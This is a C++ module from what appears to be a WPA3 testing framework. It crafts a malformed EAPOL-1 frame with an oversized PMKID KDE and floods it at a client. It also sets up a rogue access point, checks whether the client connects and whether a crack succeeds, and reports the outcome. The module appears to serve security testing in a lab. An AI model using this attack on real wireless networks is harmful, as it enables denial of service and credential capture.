#include <nlohmann/json.hpp>
#include <optional>
#include "attacks/components/setup_connections.h"
#include "attacks/mc_mitm/MonitorSocket.h"
#include "attacks/mc_mitm/wifi_util.h"
#include "ex_program/external_actors/ExternalConn.h"
#include "ex_program/hostapd/hostapd_helper.h"
#include "interrupt.h"
#include "logger/log_util.h"
#include "logger/report.h"
#include "net_parser/dot11/data.h"
#include "net_parser/eap_builder.h"
#include "net_parser/kde_defs.h"
#include "observer/tshark_wrapper.h"
#include "system/hw_capabilities.h"
#include "visual/result_helper.h"

namespace wpa3_tester::eapol_logoff {
using namespace std;
using namespace filesystem;
// Intentional malformed IE length (255) for the embedded PMKID KDE.
constexpr uint8_t MALFORMED_KDE_LEN = 0xFF;
constexpr uint64_t REPLAY_COUNTER = 5;

frame_raw_t get_malformed_eapol(const MacAddr &ap_mac, const MacAddr &sta_mac) {
	constexpr auto key_data = kde::make_pmkid_kde({}, MALFORMED_KDE_LEN);
	const auto eapol = eap::make_eapol_key({
		.protocol_version = eap::EAPOL_VERSION_2004,
		.key_info_lo = static_cast<uint8_t>(eap::KI_LO_ACK | eap::KI_LO_TYPE),
		.key_length = eap::EAPOL_KEY_LEN_CCMP_128,
		.replay_counter = REPLAY_COUNTER,
		.key_data = key_data,
	});
	return dot11::make_data_eapol_from_ap(ap_mac, sta_mac, eapol);
}

void setup_attack(RunStatus &rs) {
	components::client_ap_setup_t(rs);
	components::setup_rogue_ap(rs, nullopt);
}

void run_attack(RunStatus &rs) {
	const auto &att_cfg = rs.config().at("attack_config");
	rs.start_observers();
	const Channel channel = rs.get_actor("ap")->get_channel();
	const frame_raw_t frame = get_malformed_eapol(rs.get_actor("ap").get(SK::mac), rs.get_actor("client").get(SK::mac));
	interruptible_sleep(chrono::seconds(att_cfg.at("sleep_before_sec")));
	const auto attacker = rs.get_actor("attacker");
	const MonitorSocket sender(attacker->get(SK::iface), attacker[SK::netns]);
	const auto end_time = chrono::steady_clock::now() + chrono::seconds(att_cfg.at("attack_time"));
	while(chrono::steady_clock::now() < end_time) {
		sender.send(frame, channel);
		interruptible_sleep(chrono::milliseconds(att_cfg.at("ms_interval")));
	}
	interruptible_sleep(chrono::seconds(att_cfg.at("sleep_after_sec"))); //to check connection after attack
	if(rs.get_actor("ap")->conn) { rs.get_actor("ap")->conn->disconnect(); }
	rs.process_manager.stop_all();
}

void generate_report(
	const RunStatus &rs, const path &STA_graph_path, const path &AP_graph_path, const path &rogue_graph_path) {
	report::ReportGuard report(rs.run_folder());
	if(!report) { return; }
	report << "# Malformed EAPOL-1 DoS Attack\n\n";
	report::attack_mapping_table(report, rs);
	if(!STA_graph_path.empty()) {
		report << "### STA (client, wpa_supplicant " << hostapd::get_version(rs, "client") << ")\n";
		report << "![STA Throughput Graph](" << STA_graph_path << ")\n\n";
	}
	if(!AP_graph_path.empty()) {
		report << "### AP (ap, hostapd " << hostapd::get_version(rs, "ap") << ")\n";
		report << "![AP Throughput Graph](" << AP_graph_path << ")\n\n";
	}
	if(!rogue_graph_path.empty()) {
		report << "### Rogue AP (rogue_ap)\n";
		report << "![Rogue AP Throughput Graph](" << rogue_graph_path << ")\n\n";
	}
	report << "---\n";
}

void stats(const RunStatus &rs) {
	vector<unique_ptr<GraphElements>> elements;
	rs.log_events(elements, { DISCONNECT, CONNECT, TESTER_TAGS });
	auto [rogue_ap_connected, crack_result] = visual::helper::hostapd_mana_crack(rs, elements);
	const path STA_graph_path = observer::tshark::tshark_graph(rs, "client", elements);
	const path AP_graph_path = observer::tshark::tshark_graph(rs, "ap", elements);
	const path rogue_graph_path = observer::tshark::tshark_graph(rs, "rogue_ap", elements);
	nlohmann::json result;
	if(rogue_ap_connected) { result["rogue_ap_connected"] = rogue_ap_connected.value(); }
	if(crack_result) { result["cracked"] = crack_result.value().cracked != 0; }
	rs.save_result(result);
	generate_report(rs, STA_graph_path, AP_graph_path, rogue_graph_path);
}
}
